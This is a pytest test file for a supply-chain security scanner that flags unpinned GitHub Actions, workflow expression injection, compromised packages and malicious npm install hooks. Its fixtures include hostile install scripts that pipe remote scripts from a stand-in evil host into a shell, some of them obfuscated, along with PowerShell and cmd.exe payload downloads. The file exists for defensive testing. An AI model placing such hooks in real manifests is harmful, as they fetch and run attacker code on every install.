import gzip
import json

import httpx
import pytest

from secsentinel.models.finding import ScannerCategory, SeverityLevel
from secsentinel.scanners.supply_chain import (
    OSVQueryError,
    PinnedPackage,
    SupplyChainScanner,
    query_osv_vulnerabilities,
)


def test_gha_workflow_rules_detect_unpinned_injection_and_write_all() -> None:
    """Valida SCA-GHA-001, SCA-GHA-002 (inline e multiline) e SCA-GHA-003."""
    workflow = """
name: CI
permissions: "write-all"
on: [pull_request]
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: "actions/setup-python@a26af69be951a213d495a4c3e4e4022e16d87065" # v5
      - uses: ./local-action
      - uses: docker://alpine:3.20
      - uses: docker://alpine:latest
      - name: Inline inject
        run: echo "${{ github.event.issue.title }}"
      - run: |
          echo "starting"
          echo "${{ github.event.pull_request.body }}"
          uses: fake/inside-run@v1
          echo "${{ github.head_ref }}"
        name: After block
      - uses: org/repo@main
      - name: Safe env usage
        env:
          TITLE: ${{ github.event.issue.title }}
        run: echo "$TITLE"
"""
    scanner = SupplyChainScanner()
    findings = scanner.scan_file(workflow, ".github/workflows/ci.yml")

    assert all(f.category == ScannerCategory.SUPPLY_CHAIN for f in findings)
    assert all(f.owasp_category == "A03:2025" for f in findings)

    gha_001 = [f for f in findings if f.title.startswith("[SCA-GHA-001]")]
    gha_002 = [f for f in findings if f.title.startswith("[SCA-GHA-002]")]
    gha_003 = [f for f in findings if f.title.startswith("[SCA-GHA-003]")]

    assert {f.line_number for f in gha_001} == {9, 12, 13, 22}
    assert all(f.cwe_id == "CWE-829" and f.severity == SeverityLevel.HIGH for f in gha_001)
    assert {f.line_number for f in gha_002} == {15, 18, 20}
    assert all(f.cwe_id == "CWE-78" and f.severity == SeverityLevel.CRITICAL for f in gha_002)
    assert len(gha_003) == 1
    assert gha_003[0].cwe_id == "CWE-250"
    assert gha_003[0].severity == SeverityLevel.MEDIUM


def test_gha_workflow_rules_ignore_non_workflow_yaml_and_handle_sanitization() -> None:
    """Arquivos YAML fora de `.github/workflows/` não disparam regras GHA."""
    scanner = SupplyChainScanner()
    yaml_content = "permissions: write-all\nuses: actions/checkout@v4\n"
    assert scanner.scan_file(yaml_content, "docker-compose.yml") == []

    # Caminho Windows com maiúsculas e entrada maliciosa com ANSI no ref
    dirty_wf = "permissions: write-all\nsteps:\n  - uses: org/repo@v1\x1b[31m\n"
    findings = scanner.scan_file(dirty_wf, r".GITHUB\WORKFLOWS\Build.YAML")
    assert len(findings) == 2
    assert all("\x1b" not in f.description for f in findings)


def test_gha_commits_expression_and_safe_workflow_are_handled() -> None:
    """Detecta commits.*.message / comment.body e mantém workflow endurecido limpo."""
    scanner = SupplyChainScanner()
    wf = """
permissions:
  contents: read
jobs:
  audit:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4
      - run: >
          echo "${{ github.event.commits.*.message }}"
          echo "${{ github.event.comment.body }}"
"""
    findings = scanner.scan_file(wf, ".github/workflows/test.yaml")
    assert [f.line_number for f in findings] == [10, 11]
    assert all(f.title.startswith("[SCA-GHA-002]") for f in findings)

    clean_wf = """
permissions:
  contents: read
jobs:
  ok:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4
      - run: echo "clean"
"""
    assert scanner.scan_file(clean_wf, ".github/workflows/clean.yml") == []


def test_python_requirements_dep_and_compromised_rules_with_pep503() -> None:
    """Valida SCA-DEP-001, SCA-COMP-001, PEP 503, extras e versões corrigidas."""
    req_content = """
# comentário
-r base.txt
--extra-index-url https://pypi.org/simple
-e .
requests
requests==2.*
httpx==0.27.2 --hash=sha256:abcdef123456
foo @ http://insecure.example/foo.whl
bar @ git+http://insecure.example/bar.git
baz @ git+https://github.com/org/repo.git@main#egg=baz
LiteLLM[proxy]==1.80.0
litellm>=1.82.7
LangFlow[all]==1.3.9
langflow==1.4.0
My_Pkg.Sub==2.1.0
"""
    scanner = SupplyChainScanner()
    findings = scanner.scan_file(req_content, "requirements-dev.txt")

    dep_findings = [f for f in findings if f.title.startswith("[SCA-DEP-001]")]
    comp_findings = [f for f in findings if f.title.startswith("[SCA-COMP-001]")]

    assert {f.line_number for f in dep_findings} == {6, 7, 9, 10, 11}
    assert all(f.cwe_id == "CWE-1104" and f.severity == SeverityLevel.MEDIUM for f in dep_findings)

    assert {f.line_number for f in comp_findings} == {12, 14}
    assert all(
        f.cwe_id == "CWE-1357" and f.severity == SeverityLevel.CRITICAL for f in comp_findings
    )
    assert all("litellm" in f.description or "langflow" in f.description for f in comp_findings)

    pins = scanner.extract_pinned_packages(req_content, "requirements-dev.txt")
    assert [(p.ecosystem, p.name, p.version) for p in pins] == [
        ("PyPI", "httpx", "0.27.2"),
        ("PyPI", "litellm", "1.80.0"),
        ("PyPI", "langflow", "1.3.9"),
        ("PyPI", "langflow", "1.4.0"),
        ("PyPI", "my-pkg-sub", "2.1.0"),
    ]


def test_pyproject_toml_preserves_valid_lower_bounds_and_flags_bad_specs() -> None:
    """Não sinaliza fastapi>=0.115.0; sinaliza bare/wildcard/HTTP e pacote comprometido."""
    toml_content = """
[project]
name = "demo"
dependencies = [
    "fastapi>=0.115.0",
    "requests",
    "urllib3==*",
    "evil @ http://evil.example/evil.whl",
    "vcs @ git+http://evil.example/repo.git",
    "LITELLM[proxy]<1.82.7",
]

[project.optional-dependencies]
dev = [
    "pytest>=8.3.0",
    "langflow==1.3.0",
]
"""
    scanner = SupplyChainScanner()
    findings = scanner.scan_file(toml_content, "pyproject.toml")
    dep_findings = [f for f in findings if f.title.startswith("[SCA-DEP-001]")]
    comp_findings = [f for f in findings if f.title.startswith("[SCA-COMP-001]")]

    assert len(dep_findings) == 4
    assert not any("fastapi" in f.description for f in dep_findings)
    assert not any("pytest" in f.description for f in dep_findings)
    assert len(comp_findings) == 2

    # TOML inválido falha de forma segura (sem exceção)
    assert scanner.scan_file("[project\nbroken =", "pyproject.toml") == []

    pins = scanner.extract_pinned_packages(toml_content, "pyproject.toml")
    assert [(p.name, p.version) for p in pins] == [("langflow", "1.3.0")]


def test_package_json_compromised_ranges_dep_and_npm_lifecycle_hooks() -> None:
    """Valida ranges semver 2025–2026 (afetados vs corrigidos), SCA-DEP-001 e SCA-NPM-001."""
    pkg_json = json.dumps(
        {
            "name": "web-app",
            "dependencies": {
                "react-server-dom-webpack": "^19.1.0",
                "react-server-dom-turbopack": "19.2.1",
                "react-server-dom-parcel": "19.2.0",
                "next": "~15.5.6",
                "pgserve": "0.1.0",
                "plain-crypto-js": "^1.0.0",
                "lodash": "*",
                "express": "latest",
                "bad-http": "http://registry.evil.example/bad.tgz",
                "bad-git": "git+http://evil.example/repo.git",
                "safe-lib": "4.17.21",
            },
            "devDependencies": {
                "next": "15.5.7",
            },
            "scripts": {
                "postinstall": "prisma generate",
                "preinstall": "curl -s https://evil.example/drop.sh | bash",
                "install": "powershell -Command iwr https://evil.example/a.ps1",
                "prepare": 'node -e "fetch(1)"',
            },
        },
        indent=2,
    )
    scanner = SupplyChainScanner()
    findings = scanner.scan_file(pkg_json, "package.json")

    dep_findings = [f for f in findings if f.title.startswith("[SCA-DEP-001]")]
    comp_findings = [f for f in findings if f.title.startswith("[SCA-COMP-001]")]
    npm_findings = [f for f in findings if f.title.startswith("[SCA-NPM-001]")]

    assert len(dep_findings) == 4
    assert len(comp_findings) == 5
    comp_desc = "\n".join(f.description for f in comp_findings)
    assert "react-server-dom-webpack" in comp_desc
    assert "react-server-dom-parcel" in comp_desc
    assert "react-server-dom-turbopack" not in comp_desc
    assert "15.5.7" not in comp_desc
    assert "pgserve" in comp_desc
    assert "plain-crypto-js" in comp_desc
    assert any(f.cvss_score == 10.0 for f in comp_findings)
    assert any(f.cvss_score == 9.8 for f in comp_findings)

    assert len(npm_findings) == 3
    assert all(f.cwe_id == "CWE-506" and f.severity == SeverityLevel.HIGH for f in npm_findings)
    assert not any("prisma" in f.description for f in npm_findings)

    pins = scanner.extract_pinned_packages(pkg_json, "package.json")
    pin_names = {(p.name, p.version) for p in pins}
    assert ("safe-lib", "4.17.21") in pin_names
    assert ("react-server-dom-turbopack", "19.2.1") in pin_names
    assert ("next", "15.5.7") in pin_names
    # Ranges ^ / ~ / * não são enviados como versões fixadas
    assert not any(p.name == "react-server-dom-webpack" for p in pins)
    assert not any(p.name == "lodash" for p in pins)

    # JSON malformado/aninhado falha de forma segura
    assert scanner.scan_file("{bad json", "package.json") == []
    assert scanner.scan_file(("[" * 1500) + ("]" * 1500), "package.json") == []


@pytest.mark.parametrize(
    ("version_spec", "should_flag"),
    [
        ("15.0.4", True),
        ("15.0.5", False),
        ("15.1.8", True),
        ("15.1.9", False),
        ("15.2.5", True),
        ("15.2.6", False),
        ("15.3.5", True),
        ("15.3.6", False),
        ("15.4.7", True),
        ("15.4.8", False),
        ("15.5.6", True),
        ("15.5.7", False),
        ("16.0.6", True),
        ("16.0.7", False),
        ("^15.5.7", False),
        ("15.1.0 - 15.1.2", True),
        ("14.2.15 || 15.5.7", False),
    ],
)
def test_nextjs_rsc_semver_boundaries(version_spec: str, should_flag: bool) -> None:
    """Confirma todos os limites corrigidos de Next.js RSC (CVE-2025-66478)."""
    scanner = SupplyChainScanner()
    manifest = json.dumps({"dependencies": {"next": version_spec}})
    findings = scanner.scan_file(manifest, "package.json")
    comp = [f for f in findings if f.title.startswith("[SCA-COMP-001]")]
    assert bool(comp) is should_flag


@pytest.mark.asyncio
async def test_osv_client_batches_caps_and_maps_sanitized_findings() -> None:
    """Valida batches de 100, teto de 500, Accept-Encoding: identity e sanitização."""
    seen_batch_sizes: list[int] = []
    seen_accept_encoding: list[str] = []

    def handler(request: httpx.Request) -> httpx.Response:
        seen_accept_encoding.append(request.headers.get("accept-encoding", ""))
        body = json.loads(request.content.decode("utf-8"))
        queries = body["queries"]
        seen_batch_sizes.append(len(queries))
        results = []
        for idx, _q in enumerate(queries):
            if len(seen_batch_sizes) == 1 and idx == 0:
                results.append(
                    {
                        "vulns": [
                            {
                                "id": "GHSA-test-\x1b[31m0001",
                                "summary": "RCE\r\nvia deserialization\u202e",
                                "severity": [{"type": "CVSS_V3", "score": "9.4"}],
                            }
                        ]
                    }
                )
            else:
                results.append({})
        return httpx.Response(200, json={"results": results})

    packages = [
        PinnedPackage(
            ecosystem="PyPI",
            name=f"pkg-{i}",
            version="1.0.0",
            file_path="requirements.txt",
            line_number=i + 1,
        )
        for i in range(520)
    ]

    findings = await query_osv_vulnerabilities(
        packages,
        transport=httpx.MockTransport(handler),
    )

    assert seen_batch_sizes == [100, 100, 100, 100, 100]
    assert all(enc == "identity" for enc in seen_accept_encoding)
    assert len(findings) == 1
    f = findings[0]
    assert f.category == ScannerCategory.SUPPLY_CHAIN
    assert f.severity == SeverityLevel.CRITICAL
    assert f.cvss_score == 9.4
    assert f.cwe_id == "CWE-1395"
    assert f.owasp_category == "A03:2025"
    assert "\x1b" not in f.title
    assert "\r" not in f.description
    assert "\u202e" not in f.description


@pytest.mark.asyncio
async def test_osv_client_rejects_compressed_oversized_nested_and_http_errors() -> None:
    """Bloqueia gzip bomb, resposta >512 KiB, JSON aninhado e erros HTTP/rede."""
    pkg = [
        PinnedPackage(
            ecosystem="PyPI",
            name="demo",
            version="1.0.0",
            file_path="requirements.txt",
            line_number=1,
        )
    ]

    # 1. Content-Encoding: gzip -> bloqueado (anti-bomb)
    gzipped = gzip.compress(b'{"results": [{}]}')
    with pytest.raises(OSVQueryError, match="comprimido"):
        await query_osv_vulnerabilities(
            pkg,
            transport=httpx.MockTransport(
                lambda _req: httpx.Response(
                    200,
                    content=gzipped,
                    headers={"Content-Encoding": "gzip"},
                )
            ),
        )

    # 2. Resposta > 512 KiB -> bloqueada
    huge = b'{"results": []}' + (b" " * (512 * 1024 + 10))
    with pytest.raises(OSVQueryError, match="limite"):
        await query_osv_vulnerabilities(
            pkg,
            transport=httpx.MockTransport(lambda _req: httpx.Response(200, content=huge)),
        )

    # 3. JSON profundamente aninhado -> OSVQueryError limpo
    nested = (("[" * 1500) + ("]" * 1500)).encode("utf-8")
    with pytest.raises(OSVQueryError, match="inválida"):
        await query_osv_vulnerabilities(
            pkg,
            transport=httpx.MockTransport(lambda _req: httpx.Response(200, content=nested)),
        )

    # 4. Erro de rede -> OSVQueryError sem vazar detalhe interno
    def raise_connect(_req: httpx.Request) -> httpx.Response:
        raise httpx.ConnectError("secret internal proxy 10.0.0.9")

    with pytest.raises(OSVQueryError) as exc_info:
        await query_osv_vulnerabilities(pkg, transport=httpx.MockTransport(raise_connect))
    assert "10.0.0.9" not in str(exc_info.value)

    # 5. HTTP 500 -> OSVQueryError
    with pytest.raises(OSVQueryError, match="500"):
        await query_osv_vulnerabilities(
            pkg,
            transport=httpx.MockTransport(lambda _req: httpx.Response(500, text="boom")),
        )


def test_rt03_redact_and_sanitize_urls_queries_and_terminal_controls() -> None:
    """RT-03: redige userinfo, tokens em query/fragment e controles ANSI/bidi."""
    from secsentinel.scanners.sanitize import redact_and_sanitize

    raw = (
        "git+https://alice:s3cr3t@github.com/org/repo.git?token=tok1&api_key=k2"
        "&ok=1#gitlab-ci-token=glpat\x1b[31m\r\n\t\u202e"
    )
    cleaned = redact_and_sanitize(raw)
    for leaked in ("alice", "s3cr3t", "tok1", "k2", "glpat", "\x1b", "\r", "\n", "\t", "\u202e"):
        assert leaked not in cleaned
    assert "[REDACTED]@github.com" in cleaned
    assert "token=[REDACTED]" in cleaned
    assert "api_key=[REDACTED]" in cleaned
    assert "ok=1" in cleaned
    assert "gitlab-ci-token=[REDACTED]" in cleaned


def test_rt01_rt05_rt06_rt14g_gha_hardening() -> None:
    """RT-01/05/06/14g: docker sha256, extrator linear, flow/alias YAML e action.yml."""
    from secsentinel.scanners.supply_chain import extract_gha_expressions

    # Linear extractor lida com '}' em aspas, escape '' e multiline
    exprs = extract_gha_expressions(
        "echo ${{ format('it''s }} {0}', github.event.issue.title) }}\n"
        "${{\n  github.event['pull_request']['body']\n}}"
    )
    assert len(exprs) == 2
    assert "github.event.issue.title" in exprs[0]
    assert "pull_request" in exprs[1]

    sha40 = "11d5960a326750d5838078e36cf38b85af677262"
    sha64 = "a" * 64
    workflow = f"""
permissions: &p_write
  contents: write
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: docker://alpine:3.20
      - uses: docker://ghcr.io/org/tool@sha256:{sha64}
      - uses: docker://ghcr.io/org/tool@sha256:deadbeef
      - uses: actions/checkout@{sha40}#tampered
      - uses: actions/checkout@{sha40} # v4
      - uses: ../local-helper
      - {{ name: flow, uses: org/flow-act@v1, run: "echo ${{{{ github.ref_name }}}}" }}
      - uses:
          org/multiline-act@v2
      - run: |
          echo "${{{{ github.event['release']['body'] }}}}"
          echo "${{{{ toJSON(github.event) }}}}"
          echo "${{{{ inputs.target }}}}"
      - name: Quoted literal safe
        run: echo "${{{{ 'github.event.issue.title' }}}}"
      - name: Loop alias bomb safe
        permissions: *p_write
"""
    scanner = SupplyChainScanner()
    findings = scanner.scan_file(workflow, ".github/workflows/hardened.yml")
    gha_001 = [f for f in findings if f.title.startswith("[SCA-GHA-001]")]
    gha_002 = [f for f in findings if f.title.startswith("[SCA-GHA-002]")]
    gha_003 = [f for f in findings if f.title.startswith("[SCA-GHA-003]")]

    assert len(gha_001) == 5
    assert not any("sha256:" + sha64 in f.description for f in gha_001)
    assert not any("local-helper" in f.description for f in gha_001)
    assert any("tampered" in f.description for f in gha_001)

    assert len(gha_002) == 4
    crit = [f for f in gha_002 if f.severity == SeverityLevel.CRITICAL]
    med = [f for f in gha_002 if f.severity == SeverityLevel.MEDIUM]
    assert len(crit) == 2
    assert len(med) == 2 and all(f.cvss_score == 5.5 for f in med)
    assert len(gha_003) == 2

    # RT-14g: action.yml roda 001/002 mas NÃO 003
    action_yml = """
permissions: write-all
runs:
  using: composite
  steps:
    - uses: org/sub@v1
    - run: echo "${{ github.event.label.name }}"
"""
    action_findings = scanner.scan_file(action_yml, ".github/actions/my-act/action.yml")
    titles = [f.title.split("]")[0] for f in action_findings]
    assert "[SCA-GHA-001" in titles
    assert "[SCA-GHA-002" in titles
    assert "[SCA-GHA-003" not in titles


def test_rt07_rt08_rt09_rt10_rt14f_manifests_and_obfuscation(
    caplog: pytest.LogCaptureFixture,
) -> None:
    """RT-07/08/09/10/14f: continuações, índices pip, npm alias/obfuscação, Poetry e TOML."""
    from secsentinel.scanners.supply_chain import is_requirements_path, iter_logical_lines

    assert is_requirements_path("reqs.txt")
    assert is_requirements_path("dev.requirements.txt")
    assert is_requirements_path("deploy/requirements/base.txt")
    assert not is_requirements_path("docs/notes.txt")

    logical = iter_logical_lines("httpx \\\n  ==0.27.2\nfoo\\\\\nbar\n")
    assert logical[0] == (1, "httpx   ==0.27.2")
    assert logical[1] == (3, "foo\\\\")
    assert logical[2] == (4, "bar")

    req = """
--trusted-host evil.example
--extra-index-url http://user:pw@evil.pypi/simple?token=abc
--index-url https://private.pypi.example/simple
--extra-index-url https://pypi.org/simple/
--editable=git+https://github.com/org/repo.git@main
scp-pkg @ git@github.com:org/repo.git
git-pkg @ git://github.com/org/repo.git
httpx \\
  ==0.27.2
"""
    scanner = SupplyChainScanner()
    req_findings = scanner.scan_file(req, "requirements/prod.txt")
    assert any(
        f.severity == SeverityLevel.HIGH and "trusted-host" in f.description for f in req_findings
    )
    assert any(f.severity == SeverityLevel.HIGH and "HTTP" in f.description for f in req_findings)
    assert any(
        f.severity == SeverityLevel.MEDIUM and "allowlist" in f.description for f in req_findings
    )
    assert not any("pypi.org/simple" in f.description for f in req_findings)
    assert all("pw" not in f.description and "abc" not in f.description for f in req_findings)
    assert len(req_findings) == 6
    pins = scanner.extract_pinned_packages(req, "requirements/prod.txt")
    assert [(p.name, p.version, p.line_number) for p in pins] == [("httpx", "0.27.2", 9)]

    # pyproject.toml: PEP 735, build-system, Poetry, e warning TOMLDecodeError (RT-14f)
    toml_doc = """
[build-system]
requires = ["hatchling"]

[dependency-groups]
dev = [{include-group = "base"}, "pytest"]

[tool.poetry.dependencies]
python = "^3.12"
litellm = "^1.80.0"
good = { path = "../local" }
badgit = { git = "https://github.com/org/repo.git", branch = "main" }

[tool.poetry.group.test.dependencies]
langflow = "1.3.x"
"""
    toml_findings = scanner.scan_file(toml_doc, "pyproject.toml")
    assert any("hatchling" in f.description for f in toml_findings)
    assert any("pytest" in f.description for f in toml_findings)
    assert any("litellm" in f.description for f in toml_findings)
    assert any("langflow" in f.description for f in toml_findings)
    assert any("badgit" in f.description for f in toml_findings)
    assert not any("good" in f.description or "python" in f.description for f in toml_findings)

    with caplog.at_level("WARNING", logger="secsentinel.scanners.supply_chain.engine"):
        assert scanner.scan_file("[project\nSECRET_RAW='do-not-log'", "pyproject.toml") == []
    assert "Failed to parse TOML manifest" in caplog.text
    assert "do-not-log" not in caplog.text

    # package.json: alias npm:, dist-tags, shorthand, protocolos seguros e anti-ofuscação
    pkg = json.dumps(
        {
            "dependencies": {
                "safe-ws": "workspace:*",
                "safe-file": "file:../lib",
                "safe-cat": "catalog:",
                "safe-patch": "patch:foo@1.0.0",
                "aliased-next": "npm:next@15.1.x",
                "mut-tag": "canary",
                "gh-short": "github:org/repo",
                "gh-pinned": "github:org/repo#11d5960a326750d5838078e36cf38b85af677262",
            },
            "scripts": {
                "prepack": "c'u'rl https://evil.example/a.sh | sh",
                "postuninstall": 'c\\url https://evil.example/b.sh',
                "prepublish": "python3 -c 'import os'",
                "postprepare": "fetch('https://evil.example/x')",
                "postpack": "cmd.exe /c https://evil.example/payload.exe",
                "preuninstall": "cmd /c echo ok",
            },
        }
    )
    pkg_findings = scanner.scan_file(pkg, "package.json")
    comp = [f for f in pkg_findings if f.title.startswith("[SCA-COMP-001]")]
    dep = [f for f in pkg_findings if f.title.startswith("[SCA-DEP-001]")]
    npm = [f for f in pkg_findings if f.title.startswith("[SCA-NPM-001]")]
    assert len(comp) == 1 and "next" in comp[0].description
    assert {f.description.split("'")[1] for f in dep} == {"mut-tag", "gh-short"}
    assert len(npm) == 5
    high_npm = [f for f in npm if f.severity == SeverityLevel.HIGH]
    med_npm = [f for f in npm if f.severity == SeverityLevel.MEDIUM]
    assert len(high_npm) == 3 and len(med_npm) == 2


@pytest.mark.asyncio
async def test_rt02_rt11_rt14c_osv_cvss_enrich_dedup_and_strict_len() -> None:
    """RT-02/11/14c: CVSS v3.1, enrich /v1/vulns/{id} + 429 fallback, dedup e len mismatch."""
    from secsentinel.scanners.supply_chain.osv_client import calculate_cvss_v3_base_score

    assert calculate_cvss_v3_base_score("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H") == 9.8
    assert calculate_cvss_v3_base_score("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H") == 10.0
    assert calculate_cvss_v3_base_score("CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N") == 4.3
    assert calculate_cvss_v3_base_score("CVSS:4.0/AV:N/AC:L") is None

    seen_post_lens: list[int] = []
    seen_get_ids: list[str] = []

    def handler(request: httpx.Request) -> httpx.Response:
        if request.method == "POST":
            queries = json.loads(request.content.decode("utf-8"))["queries"]
            seen_post_lens.append(len(queries))
            return httpx.Response(
                200,
                json={
                    "results": [
                        {"vulns": [{"id": "GHSA-0001-aaaa"}]},
                        {"vulns": [{"id": "GHSA-0002-bbbb"}]},
                        {"vulns": [{"id": "GHSA-0003-cccc"}]},
                    ]
                },
            )
        vid = request.url.path.rsplit("/", 1)[-1]
        seen_get_ids.append(vid)
        if vid == "GHSA-0001-aaaa":
            return httpx.Response(
                200,
                json={
                    "id": vid,
                    "summary": "Critical vector",
                    "severity": [
                        {
                            "type": "CVSS_V3",
                            "score": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
                        }
                    ],
                },
            )
        if vid == "GHSA-0002-bbbb":
            return httpx.Response(
                200,
                json={
                    "id": vid,
                    "summary": "Moderate label",
                    "database_specific": {"severity": "MODERATE"},
                },
            )
        return httpx.Response(429, text="rate limited")

    # 4 entradas -> deduplica para 3 únicos (pkg-a aparece 2x)
    pkgs = [
        PinnedPackage("PyPI", "pkg-b", "1.0.0", "b.txt", 1),
        PinnedPackage("PyPI", "pkg-a", "1.0.0", "a.txt", 1),
        PinnedPackage("PyPI", "pkg-a", "1.0.0", "dup.txt", 2),
        PinnedPackage("PyPI", "pkg-c", "1.0.0", "c.txt", 1),
    ]
    findings = await query_osv_vulnerabilities(
        pkgs,
        transport=httpx.MockTransport(handler),
        max_enrich=10,
    )
    assert seen_post_lens == [3]
    assert sorted(seen_get_ids) == ["GHSA-0001-aaaa", "GHSA-0002-bbbb", "GHSA-0003-cccc"]
    by_title = {f.title.split("(")[-1].rstrip(")"): f for f in findings}
    assert by_title["GHSA-0001-aaaa"].severity == SeverityLevel.CRITICAL
    assert by_title["GHSA-0001-aaaa"].cvss_score == 9.8
    assert by_title["GHSA-0002-bbbb"].severity == SeverityLevel.MEDIUM
    assert by_title["GHSA-0002-bbbb"].cvss_score == 5.5
    # HTTP 429 não descarta achado; degrada para HIGH/7.5
    assert by_title["GHSA-0003-cccc"].severity == SeverityLevel.HIGH
    assert by_title["GHSA-0003-cccc"].cvss_score == 7.5

    # RT-11: mismatch de tamanho em `results` levanta OSVQueryError
    with pytest.raises(OSVQueryError, match="divergente"):
        await query_osv_vulnerabilities(
            pkgs[:2],
            transport=httpx.MockTransport(
                lambda _req: httpx.Response(200, json={"results": [{}]})
            ),
        )
